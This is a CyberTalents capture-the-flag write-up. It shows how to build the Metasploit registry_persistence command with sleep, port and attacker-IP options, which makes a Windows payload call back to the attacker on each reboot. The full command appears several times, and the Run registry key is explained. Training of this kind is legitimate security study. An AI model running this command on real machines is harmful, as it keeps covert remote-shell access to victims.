# Persistence — CyberTalents Writeup

**Challenge:** Persistence  
**Category:** General Information  
**Difficulty:** Easy  
**Points:** 50  
**Solves:** 2214  
**Platform:** CyberTalents  
**Writeup by:** zham  
**Flag:** `run exploit/windows/local/registry_persistence SLEEP_TIME=420 LPORT=1337 LHOST=192.168.0.177`

---

## Challenge Description

> *"You want to achieve persistence using Meterpreter's persistence module by creating an autorun registry file and getting a shell automatically every time the user restarts the PC"*
>
> **Persistence options:**
> - Minutes after restarting the system: **7**
> - Your Local port: **1337**
> - Your local host IP: **192.168.0.177**

---

## Solution

### Step 1: Understand the Goal

The challenge asks us to construct the correct **Metasploit Meterpreter persistence command** using the given parameters. Persistence in hacking means maintaining access to a compromised machine even after it reboots.

| Parameter | Value |
|---|---|
| **Method** | Autorun registry entry |
| **Delay (minutes after restart)** | 7 |
| **Local Port (LPORT)** | 1337 |
| **Local Host IP (LHOST)** | 192.168.0.177 |

### Step 2: Understanding Meterpreter Persistence

Once you have a Meterpreter shell on a victim machine, you want to make sure you can reconnect even if the machine restarts. The `registry_persistence` module does this by:

1. 📥 Dropping a **payload executable** on the target machine
2. 🗝️ Writing an **autorun registry key** so the payload runs every time Windows starts
3. ⏰ Waiting `SLEEP_TIME` seconds after startup before calling back
4. ☎️ The payload calls back to your **LHOST:LPORT** automatically

### Step 3: Build the Command

The correct Metasploit module for registry-based persistence is:
```
exploit/windows/local/registry_persistence
```

The required options based on the challenge parameters:

| Option | Value | Meaning |
|---|---|---|
| `SLEEP_TIME` | `420` | Wait **420 seconds** (7 min × 60) after restart before connecting back |
| `LPORT` | `1337` | Attacker's listening **port** |
| `LHOST` | `192.168.0.177` | Attacker's **IP address** |

> 💡 **Key conversion:** The challenge says *"7 minutes"* — but `SLEEP_TIME` takes **seconds**, so 7 × 60 = **420**

Putting it all together:

```
run exploit/windows/local/registry_persistence SLEEP_TIME=420 LPORT=1337 LHOST=192.168.0.177
```

---

## Flag

```
run exploit/windows/local/registry_persistence SLEEP_TIME=420 LPORT=1337 LHOST=192.168.0.177
```

---

## Key Takeaway

This challenge tests knowledge of **Metasploit post-exploitation persistence** and unit conversion. Two things to remember:

- The correct module is `exploit/windows/local/registry_persistence` — not the generic `persistence` script
- `SLEEP_TIME` is in **seconds**, so always convert minutes × 60 before entering the value

Registry persistence works by writing a payload path into Windows autorun keys (e.g., `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`), silently reconnecting to the attacker every time the machine boots.
